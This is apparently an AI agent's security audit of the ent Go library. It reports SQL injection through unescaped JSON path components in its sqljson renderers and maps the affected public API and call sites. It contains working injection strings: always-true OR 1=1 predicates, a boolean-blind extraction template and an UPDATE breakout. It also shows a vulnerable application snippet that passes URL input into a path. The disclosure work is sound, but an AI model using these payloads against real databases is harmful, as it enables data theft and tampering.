# Agent A — SQL Injection via `dialect/sql/sqljson/sqljson.go` JSON path components

Repo: `/home/user/ent` (upstream master, read-only audit). Go 1.24.7. Module `entgo.io/ent`.
All claims below are **empirically validated** by running the real public API through a scratch
program with a `replace entgo.io/ent => /home/user/ent` directive (output reproduced inline).

---

## 1. Mechanism (file:line + injection strings + resulting SQL)

The three path renderers write JSON path components into **single-quoted SQL string literals with
no single-quote escaping**. Any component containing a `'` (Postgres) or that reaches the `default`
branch (MySQL) breaks out of the literal.

### 1a. `mysqlPath` — `dialect/sql/sqljson/sqljson.go:556`
```go
b.WriteString(`'$`)
for _, p := range p.Path {
    switch _, isIndex := isJSONIdx(p); {
    case isIndex:                                     b.WriteString(p)
    case p == "*" || isQuoted(p) || isIdentifier(p):  b.WriteString("." + p)
    default:                                          b.WriteString(`."` + p + `"`)   // <-- unescaped
    }
}
b.WriteByte('\'')
```
The whole path is wrapped in `'$...'`. The `default` arm emits the raw component inside `."<p>"`.
No branch escapes `'`.

**Bypass analysis (isQuoted / isIdentifier):** The `default` branch is reached whenever the
component is *not* a JSON index, *not* `*`, *not* double-quote wrapped (`isQuoted`), and *not* a pure
`[A-Za-z_][A-Za-z0-9_]*` identifier (`isIdentifier`). Any component containing `'` fails all three
predicates → falls to `default` → the `'` is emitted verbatim. `isIdentifier` is the only genuine
allowlist, but it is one arm of an `||`; failing it does **not** reject input, it just falls through
to the emitting `default`. (`isQuoted` is *also* exploitable: it writes `.`+comp verbatim, so
`"a'x"` carries a `'` through.)

**Injection component:** `` a') OR 1=1 --  `` (trailing space)
**Resulting SQL (validated, MySQL, `HasKey("a", Path("a') OR 1=1 -- "))`):**
```
SELECT * FROM `users` WHERE JSON_EXTRACT(`a`, '$."a') OR 1=1 -- "') IS NOT NULL
```
The literal `'$."a'` closes, `)` closes `JSON_EXTRACT`, `OR 1=1` is injected, `-- ` comments the
tail → always-true predicate. Same via `ValueEQ("a","x",DotPath("a') OR 1=1 -- "))`:
```
... WHERE JSON_EXTRACT(`a`, '$."a') OR 1=1 -- "') = ?     (ARGS:[x])
```

### 1b. `pgTextPath` — `dialect/sql/sqljson/sqljson.go:572`
```go
b.Ident(p.Ident)
for i, s := range p.Path {
    b.WriteString("->")
    if p.Unquote && i == len(p.Path)-1 { b.WriteString(">") }
    if idx, ok := isJSONIdx(s); ok { b.WriteString(idx) } else {
        b.WriteString("'" + s + "'")     // <-- unescaped single-quoted key
    }
}
```
Even simpler than MySQL: **any** non-index component is emitted as `'<s>'` with no escaping. There
is not even an identifier check.

**Injection component (arg-preserving, cleanest):** `` a' OR 1=1 OR "a"->>'a ``
**Resulting SQL (validated, Postgres, `ValueEQ("a","x",Path("a' OR 1=1 OR \"a\"->>'a"))`):**
```
SELECT * FROM "users" WHERE "a"->>'a' OR 1=1 OR "a"->>'a' = $1     (ARGS:[x])
```
Perfectly valid, `$1` still bound, `OR 1=1` makes it always true. A subquery variant
(`HasKey("a", Path("a' OR (SELECT 1)=1 -- "))`) validated to:
```
... WHERE "a"->'a' OR (SELECT 1)=1 -- ' IS NOT NULL
```
(boolean-blind exfiltration vector — swap in `(SELECT substr(secret,1,1)='x')`).

### 1c. `pgArrayPath` — `dialect/sql/sqljson/sqljson.go:588`
```go
b.WriteString("'{")
for i, s := range p.Path {
    if i > 0 { b.Comma() }
    if idx, ok := isJSONIdx(s); ok { s = idx }
    b.WriteString(s)                     // <-- raw, unescaped
}
b.WriteString("}'")
```
Used **only** in Postgres `Append` (`dialect.go:154,166`) as the `jsonb_set(col, '{path}', …)` path
argument, i.e. inside an **UPDATE**. Component is emitted raw inside `'{…}'`.

**Injection component:** `` a}','["pwn"]'::jsonb) , x = (SELECT current_user) WHERE ('1'='1 ``
**Resulting SQL (validated, `Append(u,"c",[]string{"z"}, Path(<above>))`):**
```
UPDATE "users" SET "c" = CASE WHEN (("c"->'a}','["pwn"]'::jsonb) , x = (SELECT current_user)
WHERE ('1'='1')::jsonb IS NULL OR …) THEN jsonb_set("c", '{a}','["pwn"]'::jsonb) ,
x = (SELECT current_user) WHERE ('1'='1}', $1, true) ELSE … END
```
Breaks out of `'{a}'` and injects arbitrary `UPDATE` clauses (set other columns, add `WHERE`).
Highest-impact sink because it is a **write** statement.

### 1d. `ParsePath` — `dialect/sql/sqljson/sqljson.go:607` (the gate that lets `'` through)
Splits only on `.` `[` `]` `"`. Every other byte (including `'`, space, `=`, `(`, `)`, `;`, `-`)
falls to the `default` case and is retained inside the segment. Confirmed: `DotPath("a' OR 1=1")`
yields the single component `["a' OR 1=1"]`.
**Constraints on the `DotPath` vector only:** `ParsePath` errors on an **unbalanced `"`**, an empty
/ unbalanced `[`, or a non-numeric `[...]` index; `DotPath` swallows the error (`path,_ :=`) and
yields an empty path (predicate degrades, no injection). So a `DotPath` payload must avoid stray `"`
and `[`. **`Path(...)` performs zero validation** — raw variadic strings straight to the sink, no
restrictions at all. Both are public.

### 1e. Secondary vector — the `column` identifier (`b.Ident` / `Quote`)
`dialect/sql/builder.go:3067` `Ident` writes the column **raw** (no quoting) when it looks like a
function (`isFunc`: contains `(` and `)`), contains a backtick/`"` (`isIdent`), contains `" AS "`
(`isAlias`), or starts with `DISTINCT`/`ALL`/`WITH ROLLUP`. `Quote` (`:3049`) wraps in backticks/
quotes **without doubling embedded quote chars**. Validated:
`ValueEQ("f(x)) OR 1=1 -- ",1,Path("k"))` →
```
SELECT * FROM `users` WHERE JSON_EXTRACT(f(x)) OR 1=1 -- , '$.k') = ?
```
So **both column and path reach unparameterized sinks**. In practice the column is almost always a
fixed schema field, so the path is the primary vector — but an app that passes a user-chosen column
is equally injectable.

---

## 2. Public API → sink map

| Public func | column → sink? | path → sink? | sink(s) |
|---|---|---|---|
| `HasKey` | yes (`Ident`) | **yes** | mysqlPath / pgTextPath (+ SQLite `JSON_TYPE`) |
| `ValueEQ/NEQ/GT/GTE/LT/LTE` | yes | **yes** | valuePath→value→pgTextPath / mysqlFunc(JSON_EXTRACT) |
| `ValueContains` | yes | **yes** | mysqlPath / pgTextPath (`@>`) |
| `StringHasPrefix/Suffix/Contains` | yes | **yes** | value→pgTextPath / JSON_UNQUOTE(JSON_EXTRACT) |
| `ValueIsNull/ValueIsNotNull` | yes | **yes** | mysqlPath / pgTextPath / JSON_TYPE |
| `LenEQ/NEQ/GT/GTE/LT/LTE`, `LenPath`, `OrderLen[Desc]` | yes | **yes** | length→pgTextPath / mysqlFunc(JSON_LENGTH/ARRAY_LENGTH) |
| `ValueIn/ValueNotIn` | yes | **yes** | valuePath→… |
| `OrderValue/OrderValueDesc` | yes | **yes** | ValuePath→valuePath→… |
| `ValuePath` | yes | **yes** | valuePath→… (also used as a nested arg) |
| `Path(...)` | n/a | **yes, unvalidated** | populates `PathOptions.Path` verbatim |
| `DotPath(...)` | n/a | **yes** (via ParsePath; `'` allowed) | populates `PathOptions.Path` |
| `Append[T]` | yes | **yes** | mysqlPath (my/sqlite) / **pgArrayPath** (pg, UPDATE) |

Every path-accepting function funnels through `identPath()` → one of `value`/`length`/`mysqlPath`/
`pgArrayPath`, all unescaped. No parameterization of the path is possible in any dialect.

---

## 3. Completeness gate (ripgrep) + tree-wide site list

**Rule A — locate every sink call site:**
```
rg -n --pcre2 -g '*.go' '\bsqljson\.(Path|DotPath|ValuePath|HasKey|Value(EQ|NEQ|GT|GTE|LT|LTE|Contains|IsNull|IsNotNull|In|NotIn)|String(HasPrefix|HasSuffix|Contains)|Len(EQ|NEQ|GT|GTE|LT|LTE|Path)|Order(Value|ValueDesc|Len|LenDesc)|Append)\s*\('
```
→ **166** call sites across 11 `.go` files (validated: finds all known usages incl. sqljson_test.go
and json_test.go).

**Rule B — flag DANGEROUS sites (path arg is not a string literal):**
```
rg -n --pcre2 -g '*.go' '\bsqljson\.(DotPath|Path|ValuePath)\(\s*(?!")[^)]'
```
**Rule B2 — flag dynamic column arg (not a literal, not a `X.FieldY` constant):**
```
rg -n --pcre2 -g '*.go' '\bsqljson\.(HasKey|Value\w+|String\w+|Order\w+|Len\w+)\(\s*(?!")[A-Za-z_][\w.]*\s*,' -g '!*_test.go' | rg -v '\b\w+\.Field[A-Z]'
```
Result of B and B2 tree-wide (incl. `examples/`, `entc/integration/`, generated `ent/`): the **only**
hits are `//` doc-comment lines in `sqljson.go` (L371, L477). Excluding comments and also checking
slice-spread/variable forms: **NONE**. i.e. across all 166 sites, **every path is a compile-time
string literal and every column is a string literal or a generated `Field*` constant.**

**Site classification:**
- `dialect/sql/sqljson/sqljson_test.go`, `entc/integration/json/json_test.go`,
  `dialect/sql/schema/writer_test.go` — tests; all paths constant literals → **SAFE (constant)**.
- `entc/integration/json/ent/user_update.go`, `.../migrate/entv2/user_update.go`,
  `entc/integration/ent/fieldtype_update.go`, `entc/integration/edgefield/ent/info_update.go`,
  `examples/migration/ent/user_update.go`, `examples/privacytenant/ent/user_update.go` — **generated**
  code, all `sqljson.Append(u, <pkg>.Field*, value)` with a **constant column and NO path option** →
  **SAFE**.
- `examples/migration/ent/migrate/migratedata/migratedata.go:38,61` — hand-written,
  `ValueIsNull(user.FieldTags)` / `ValueContains(user.FieldTags,"org")`, constant column, no path →
  **SAFE**.
- `doc/**` (md/blog) — non-compiled illustrations.

No **dangerous** (variable/user-derived path or column) call site exists inside the ent repository.

---

## 4. Generated code exposure

- `entc/gen/template/dialect/sql/update.tmpl:126-132` is the only generator template touching
  sqljson: it emits `sqljson.Append(u, {{$.Package}}.{{$f.Constant}}, value)` — **constant column,
  no path**. So generated append code is safe.
- `rg` over `*_query.go` for `sqljson|DotPath|ValuePath|Path(` → **no files**. ent does **not**
  generate JSON-path predicates (HasKey/Value*/…) into query builders. Those helpers are library
  primitives an application calls **manually**; the generator never wires user input into them.
- `entc/gen` has no template that forwards a caller-supplied path/column into a sqljson sink.

**Conclusion:** ent's own generated/library code never feeds untrusted data into these sinks.

---

## 5. Exploit chain, impact, severity, caveats

**Entry point (application-supplied):** an app exposing JSON filtering, e.g.
```go
// user controls ?path=... &val=...
client.User.Query().Where(func(s *sql.Selector){
    s.Where(sqljson.ValueEQ(user.FieldMeta, val, sqljson.DotPath(r.URL.Query().Get("path"))))
}).All(ctx)
```
or the common GraphQL/REST pattern of mapping a client "JSON key/pointer" string into
`sqljson.Path(userKey)` / `DotPath(userDotted)`.

**Trust flow:** untrusted string → `Path`/`DotPath`(→`ParsePath`, which preserves `'`) →
`PathOptions.Path` → `mysqlPath`/`pgTextPath`/`pgArrayPath` → single-quoted literal with no escaping
→ raw SQL string handed to the driver.

**Sink → impact:**
- Read predicates (`Value*`, `HasKey`, `String*`, `Len*`, `Order*`): `OR 1=1` auth/row-filter
  bypass (return all rows incl. other tenants); boolean-blind extraction via injected
  `(SELECT …)=…`; `UNION`/stacked queries where the driver permits. Validated always-true payloads
  for MySQL and Postgres above.
- `Append` (`pgArrayPath`, Postgres UPDATE): inject arbitrary `SET col = …` / `WHERE` into an UPDATE
  → data tampering, privilege escalation (e.g. set a `role`/`is_admin` JSON or scalar column),
  mass-update. Validated breakout above.

**Required privilege:** only whatever lets the attacker reach the app endpoint that passes the value
as a path/column — no DB creds. Impact runs at the app's DB role.

**Reachability caveats (adversarial-honest):**
- This is a **latent library-level injection**. It is NOT exploitable through ent's generated
  entity API alone: `client.T.Query().Where(t.MetaEQ(...))`-style generated predicates never invoke
  sqljson with user paths, and generated `Append` uses constant columns and no path (§3, §4).
- Exploitability **requires the downstream application to pass untrusted input as a path component
  (`Path`/`DotPath`) or as the `column`**. The library’s own docs actively encourage
  `DotPath(userPointer)`-style usage, so this is a realistic and easy mistake, but it is not
  triggered by ent itself.
- `DotPath` payloads must avoid unbalanced `"` and stray `[` (ParsePath rejects them); `'`, spaces,
  `=`, `()`, `;`, `--` are all fine. **`Path(...)` has no restrictions whatsoever.**
- The `column` vector additionally needs the column to look like a func/contain a quote char; the
  path vector needs nothing special.

**Severity:** High (CVSS ~8.x) as a library defect: a security-sensitive helper marketed for
building JSON filters silently forwards attacker text into raw SQL with no escaping and no way to
parameterize the path. The correct fix is to escape `'` (double it) in all three renderers and/or
reject components that are not valid JSON path tokens — but per instructions, **no fix applied**.
